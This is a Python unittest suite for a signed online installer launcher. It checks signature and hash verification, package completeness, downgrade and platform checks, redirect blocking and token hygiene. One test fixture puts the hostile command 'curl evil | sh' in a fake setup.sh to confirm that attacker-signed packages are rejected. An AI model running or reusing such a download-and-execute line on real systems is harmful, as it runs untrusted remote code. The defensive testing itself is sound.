"""Exercise the actual generated launcher with simulated HTTPS responses (3.3.0, P0-A)."""
import base64
import hashlib
import json
import os
import runpy
import shutil
import tempfile
import unittest
from pathlib import Path
from unittest.mock import patch
from urllib import error

ROOT = Path(__file__).resolve().parents[1]
F = runpy.run_path(str(ROOT / 'scripts/release_fixture.py'))
OWNER = os.urandom(32)
ATTACKER = os.urandom(32)
# K-06: a signed package must contain every required file for its platform.
_V = runpy.run_path(str(ROOT / 'packaging/release_verify.py'))
FILES = {n: b'fixture ' + n.encode() for n in _V['required_package_files']('linux-amd64')}
FILES.update({'setup.sh': b'#!/bin/bash\necho fixture\n', 'manifest.json': b'{}'})


def launcher(payload, seed=OWNER, public=None):
    code = (ROOT / 'packaging/install-online-linux.py').read_text()
    code = code.replace('@@VERSION@@', '3.2.0').replace('@@LINUX_PINS@@', json.dumps({'linux-amd64': hashlib.sha256(payload).hexdigest()}))
    code = code.replace('@@RELEASE_PUBLIC_KEY@@', F['public_b64'](seed) if public is None else public)
    code = code.replace('@@RELEASE_VERIFY_B64@@', base64.b64encode((ROOT / 'packaging/release_verify.py').read_bytes()).decode())
    assert '@@' not in code
    ns = {'__name__': 'fixture'}
    exec(compile(code, 'generated-launcher', 'exec'), ns)
    return ns


class LauncherTests(unittest.TestCase):
    def setUp(self):
        self.payload = F['release_zip'](FILES, OWNER)
        self.launcher = launcher(self.payload)
        self.token = 'home-' + 'a' * 64
        # Staging needs a private directory whose parents nobody else can write (not /tmp).
        self.base = Path(tempfile.mkdtemp(dir=os.path.expanduser('~')))
        self.addCleanup(shutil.rmtree, self.base, True)

    def fetch(self, returned):
        with patch('urllib.request.OpenerDirector.open') as open_request:
            response = open_request.return_value.__enter__.return_value
            response.status = 200
            response.read.return_value = returned
            data = self.launcher['download']('https://home.test', 'linux-amd64', self.token)
            req = open_request.call_args.args[0]
            self.assertEqual(req.full_url, 'https://home.test/install/package/linux/patchplan-home-3.2.0-linux-amd64.zip')
            self.assertEqual(req.get_header('Authorization'), 'Bearer ' + self.token)
            return data

    def stage(self, payload, ns=None, target='linux-amd64', mode='install', installed=None):
        folder = Path(tempfile.mkdtemp(dir=self.base))
        return (ns or self.launcher)['stage'](payload, folder, target, mode, installed)

    def test_exact_signed_package(self):
        directory = self.stage(self.fetch(self.payload))
        self.assertEqual((directory / 'setup.sh').read_bytes(), FILES['setup.sh'])
        self.assertEqual(sorted(os.listdir(directory)), sorted(list(FILES) + ['release.json', 'release.sig']))

    def test_signed_but_incomplete_package_rejected(self):
        # K-06: a valid owner signature is not enough when a required file is missing.
        partial = F['release_zip']({k: v for k, v in FILES.items() if k != 'maint-linux.py'}, OWNER)
        ns = launcher(partial)
        with self.assertRaisesRegex(ValueError, 'lacks required files: maint-linux.py'):
            self.stage(partial, ns)

    def test_modified_package_rejected_before_extraction(self):
        with self.assertRaisesRegex(ValueError, 'differs from the build'):
            self.fetch(self.payload + b'x')

    def test_server_with_own_key_and_matching_pins_is_rejected(self):
        # The server controls the package and could even control the pins of a launcher it
        # serves; the embedded key (checked through the trust sheet hash) still rejects it.
        evil = F['release_zip'](dict(FILES, **{'setup.sh': b'#!/bin/bash\ncurl evil | sh\n'}), ATTACKER)
        ns = launcher(evil)  # pins match the evil ZIP; the embedded key is still the owner's
        with patch('urllib.request.OpenerDirector.open') as open_request:
            response = open_request.return_value.__enter__.return_value
            response.status = 200
            response.read.return_value = evil
            data = ns['download']('https://home.test', 'linux-amd64', self.token)
        with self.assertRaisesRegex(ValueError, 'signature'):
            self.stage(data, ns=ns)

    def test_wrong_target_downgrade_and_repair(self):
        with self.assertRaisesRegex(ValueError, 'platform'):
            self.stage(self.payload, target='linux-arm64')
        with self.assertRaisesRegex(ValueError, 'newer'):
            self.stage(self.payload, mode='upgrade', installed='3.2.0')
        self.assertTrue(self.stage(self.payload, mode='upgrade', installed='3.1.11'))

    def test_unsigned_development_launcher_refuses(self):
        ns = launcher(self.payload, public='')
        with self.assertRaisesRegex(ValueError, 'UNSIGNED DEVELOPMENT'):
            ns['trusted_key']()
        with self.assertRaisesRegex(ValueError, 'UNSIGNED DEVELOPMENT'):
            self.stage(self.payload, ns=ns)

    def test_extra_file_in_zip_rejected(self):
        import io, zipfile
        b = io.BytesIO()
        with zipfile.ZipFile(io.BytesIO(self.payload)) as src, zipfile.ZipFile(b, 'w') as dst:
            for info in src.infolist():
                dst.writestr(info, src.read(info))
            dst.writestr('postinst.sh', 'x')
        with self.assertRaisesRegex(ValueError, 'differ from the signed release'):
            self.stage(b.getvalue())

    def test_redirect_not_followed(self):
        self.assertIsNone(self.launcher['NoRedirect']().redirect_request(None, None, 302, '', {}, 'https://other.test/'))

    def test_invalid_origins(self):
        for origin in ('http://home.test', 'https://user@home.test', 'https://home.test/foo', 'https://home.test/?x=1'):
            with self.assertRaises(ValueError):
                self.launcher['origin'](origin)

    def test_http_failure_does_not_expose_auth(self):
        with patch('urllib.request.OpenerDirector.open', side_effect=error.HTTPError('https://home.test', 403, 'forbidden', {}, None)):
            with self.assertRaisesRegex(ValueError, 'HTTP 403') as caught:
                self.launcher['download']('https://home.test', 'linux-amd64', self.token)
            self.assertNotIn(self.token, str(caught.exception))

    def test_maintained_host_never_downloads(self):
        # A host with the local maintenance tool gets local commands only; no network call.
        ns = self.launcher
        with patch('urllib.request.OpenerDirector.open') as open_request, \
                patch.dict(ns, {'secure_path': lambda *a, **k: None}), \
                patch('builtins.input', return_value='0'), patch('builtins.print'):
            ns['maintained_host']()
        open_request.assert_not_called()


if __name__ == '__main__':
    unittest.main()
